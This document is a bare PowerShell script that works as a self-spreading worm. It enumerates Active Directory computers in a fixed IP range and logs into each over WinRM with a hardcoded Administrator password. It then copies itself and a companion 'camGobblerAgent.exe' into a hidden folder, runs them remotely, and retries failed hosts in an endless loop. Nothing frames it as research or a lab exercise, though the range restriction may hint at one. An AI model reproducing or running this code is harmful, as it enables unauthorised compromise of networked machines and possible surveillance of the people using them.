function fileTransfer($session, $sourcePath, $name) {
    $destination = Invoke-Command -Session $session -ErrorAction Stop -ArgumentList $name -ScriptBlock {
        param($fileName)
        $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
        if (-not (Test-Path -LiteralPath $localFolder -ErrorAction Stop)) {
            New-Item -Path $localFolder -ItemType Directory -Force -ErrorAction Stop | Out-Null
            $item = Get-Item -Path $localFolder -ErrorAction Stop
            $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
        }
        Join-Path -Path $localFolder -ChildPath $fileName
    }
    Copy-Item -LiteralPath $sourcePath -Destination $destination -ToSession $session -Force -ErrorAction Stop
    Write-Host "Copied '$sourcePath' to '$destination'."
}

function Remove-LocalAndRemoteCopies($sharePath, $hostInfoMapping, $adminCredential) {
    #clean up local copies
    if (Test-Path $sharePath) {
        Remove-Item -Path $sharePath -Recurse -Force
        Write-Host "Removed local directory at '$sharePath'."
    }
    foreach ($machine in $hostInfoMapping.Keys) {
        if ($hostInfoMapping[$machine]["WinRM"]) {
            Invoke-Command -ComputerName $machine -Credential $adminCredential -ScriptBlock {        
                $remoteFolder = "C:\rep_dir_$env:COMPUTERNAME"
                param($remoteFolder)
                if (Test-Path $remoteFolder) {
                    Remove-Item -Path $remoteFolder -Recurse -Force
                    Write-Host "Removed remote directory at '$remoteFolder'."
                }
            } -ArgumentList $remoteFolder -ErrorAction SilentlyContinue
        }
    }
}


# check if handled host list exists and is not empty
$selfPath = [System.Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
$name = [System.IO.Path]::GetFileName($selfPath)
$shareName = "rep_dir_$env:COMPUTERNAME"
$sharePath = "C:\$shareName"
$hasMutex = $false
$mutex = $null
$camExeName = "camGobblerAgent.exe"
$camPath = Join-Path -Path (split-path $selfPath -Parent) -ChildPath $camExeName

Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
    CommandLine = $camPath
}

try {
    #MUTEX
    $mutexName = "Global\rep_dir_$env:COMPUTERNAME"
    $mutex = New-Object System.Threading.Mutex($false, $mutexName)
    try {
        $hasMutex = $mutex.WaitOne(0)
    } catch [System.Threading.AbandonedMutexException] {
        $hasMutex = $true
    }

    if (-not $hasMutex) {
        Write-Host "Another instance is already running. Exiting."
        exit
    }

    if (-not (Test-Path $sharePath)) {
        New-Item -Path $sharePath -ItemType Directory -Force
    }

    $handledHostListPath = "$sharePath\handledHosts.txt"
    $handledHostsListExists = $false
    $isHandledHostListEmpty = $false
    $handledHostsList = @()

    $adminUName = "Administrator"
    $adminPassword = "Superhemmelig123!"
    $adminCredential = New-Object System.Management.Automation.PSCredential ($adminUName, (ConvertTo-SecureString $adminPassword -AsPlainText -Force))

    $allowedRangesPattern = "192.168.7[0-4].*"

    $selfMachine = $env:COMPUTERNAME
    Write-Host "Self machine: $selfMachine"

    if (Test-Path -Path $handledHostListPath -PathType Leaf) {
        $handledHosts = Get-Content -Path $handledHostListPath
        if ($handledHosts.Count -eq 0) {
            Write-Host "Handled host list is empty."
            $isHandledHostListEmpty = $true
        } else {
            $handledHostsListExists = $true
        }
    } else {
        Write-Host "Handled host list does not exist."
    }

    if ($handledHostsListExists -and -not $isHandledHostListEmpty) {
        $handledHosts = Get-Content -Path $handledHostListPath

        Write-Host "Handled host list exists and is not empty."
        Write-Host "Handled hosts:"
        Write-Host "Will ignore these hosts in future operations."

        foreach ($hostEntry in $handledHosts) {
            $h, $ip = $hostEntry -split '[+,]', 2
            $h = $h.Trim()
        
            $handledHostsList += $h
            Write-Host "`tHost: $h, IP: $ip"
        }
    }

    $selfIP = (Get-NetIPAddress -AddressFamily IPv4).IPAddress -join ', '
    $selfHostEntry = "$selfMachine+$selfIP"

    if ( $selfMachine -notin $handledHostsList) {
        Add-Content -LiteralPath $handledHostListPath -Value $selfHostEntry
        Write-Host "Added self machine to handled host list: $selfMachine"
    }

    $machinesInAD = ([adsisearcher]"objectClass=computer").Findall() | ForEach-Object { $_.Properties.name }
    Write-Host "Machines discovered in AD:"
    $machinesInAD | ForEach-Object { Write-Host "`t$_" }

    $hostInfoMapping = @{}
    foreach ($machine in $machinesInAD) {
        if ($machine -eq $selfMachine) {
            Write-Host "Skipping self machine: $selfMachine"
            continue
        }

        if ($machine -in $handledHostsList) {
            Write-Host "Skipping already handled host: $machine"
            continue
        }
        try {
            $ips = @(Resolve-DnsName -Name $machine -ErrorAction Stop |
                Where-Object { $_.IPAddress } | ForEach-Object { $_.IPAddress })
        } catch {
            Write-Warning "DNS lookup failed for ${machine}: $_"
            continue
        }
        # test connectivity to the resolved IP addresses
        $pingSuccess = $false
        foreach ($ip in $ips) {
            if (Test-Connection -ComputerName $ip -Count 1 -Quiet) {
                $pingSuccess = $true
                break
            }
        }
        if (-not $pingSuccess) {
            Write-Warning "Skipping ${machine}: unable to reach any resolved IP addresses."
            continue
        }
        if ($ips.Count -eq 0 -or @($ips | Where-Object { $_ -notlike $allowedRangesPattern }).Count -gt 0) {
            Write-Warning "Skipping ${machine}: no IP addresses found or an address is outside the allowed range."
            continue
        }
        $hostInfoMapping[$machine] = @{ "IPv4" = $ips; "WinRM" = $false }
    }

    if ($hostInfoMapping.Count -eq 0) {
        Write-Host "No hosts to process."
        return
    }

    Write-Host "Host to IP mapping:"
    $hostInfoMapping.GetEnumerator() | ForEach-Object { 
        $key = $_.Key
        $value = $_.Value
        $ip = $value["IPv4"] -join ', '
        Write-Host "`t$key -> IP: $ip"
    }

    $failedHosts = @()

    foreach ($machine in $hostInfoMapping.Keys) {
        Write-Host "--------------------------------------------------"
        $session = $null
        try {
            $session = New-PSSession -ComputerName $machine -Credential $adminCredential -ErrorAction Stop
            $hostInfoMapping[$machine]["WinRM"] = $true
            Write-Host "Running command on $machine..."
            $commandResult = Invoke-Command -Session $session -ScriptBlock { hostname; whoami } -ErrorAction Stop
            #check if already handled
            $commandResult2 = Invoke-Command -Session $session -ScriptBlock { Test-Path -LiteralPath "C:\rep_dir_$env:COMPUTERNAME" } -ErrorAction SilentlyContinue
            if ($commandResult2) {
                Write-Host "$machine has already been handled."
                continue
            }
            Write-Host "Command result for $machine ->  $commandResult"
            fileTransfer $session $selfPath $name
            fileTransfer $session $handledHostListPath "handledHosts.txt"
            fileTransfer $session $camPath $camExeName

            # run self copy on the remote machine
            $runResult = Invoke-Command -Session $session -ScriptBlock { 
                $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
                $exePath = Join-Path -Path $localFolder -ChildPath $using:name
                Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
                    CommandLine = $exePath
                } -ErrorAction Stop 
            } -ErrorAction Stop

            Write-Host "Successfully handled $machine."
        } catch {
            Write-Error "Failed to handle ${machine}: $_" -ErrorAction Continue
            $failedHosts += $machine
        } finally {
            if ($session) {
                Remove-PSSession -Session $session
            }            
            Add-Content -LiteralPath $handledHostListPath -Value "$machine+$($hostInfoMapping[$machine]['IPv4'] -join ', ')" -ErrorAction Stop
        }
        Write-Host "--------------------------------------------------"
    }
    
    if ($failedHosts.Count -gt 0) {
        Write-Warning "The following hosts failed to be handled: $($failedHosts -join ', ')" -ForegroundColor Red
    }

    $iter = 0

    while ($failedHosts.Count -gt 0) {
        $iter++
        Write-Host "Retry iteration $iter for failed hosts..."
        $copyFailedHosts = $failedHosts.ToArray()

        foreach ($machine in $copyFailedHosts) {
            Write-Host "------------------Trying failed host $machine again------------------------"
            $session = $null
            try {
                $session = New-PSSession -ComputerName $machine -Credential $adminCredential -ErrorAction Stop
                $hostInfoMapping[$machine]["WinRM"] = $true
                Write-Host "Running command on $machine..."
                $commandResult = Invoke-Command -Session $session -ScriptBlock { hostname; whoami } -ErrorAction Stop

                Write-Host "Command result for $machine ->  $commandResult"
                fileTransfer $session $selfPath $name
                fileTransfer $session $handledHostListPath "handledHosts.txt"
                fileTransfer $session $camPath $camExeName

                # run self copy on the remote machine
                $runResult = Invoke-Command -Session $session -ScriptBlock { 
                    $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
                    $exePath = Join-Path -Path $localFolder -ChildPath $using:name
                    Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
                        CommandLine = $exePath
                    } -ErrorAction Stop 
                } -ErrorAction Stop    
                
                $failedHosts = $failedHosts | Where-Object { $_ -ne $machine }
                Write-Host "Successfully handled $machine."
            } catch {
                Write-Error "Failed to handle ${machine}: $_" -ErrorAction Continue
                if (-not $failedHosts.Contains($machine)) {
                    $failedHosts += $machine
                }

            } finally {
                if ($session) {
                    Remove-PSSession -Session $session
                }            
            }
            Write-Host "--------------------------------------------------"
        }
        Start-Sleep -Duration "00:00:01"    
    }
  
} finally {
    if ($hasMutex) { $mutex.ReleaseMutex() }
    if ($mutex) { $mutex.Dispose() }
    Write-Host "Script execution completed." -ForegroundColor Cyan
}

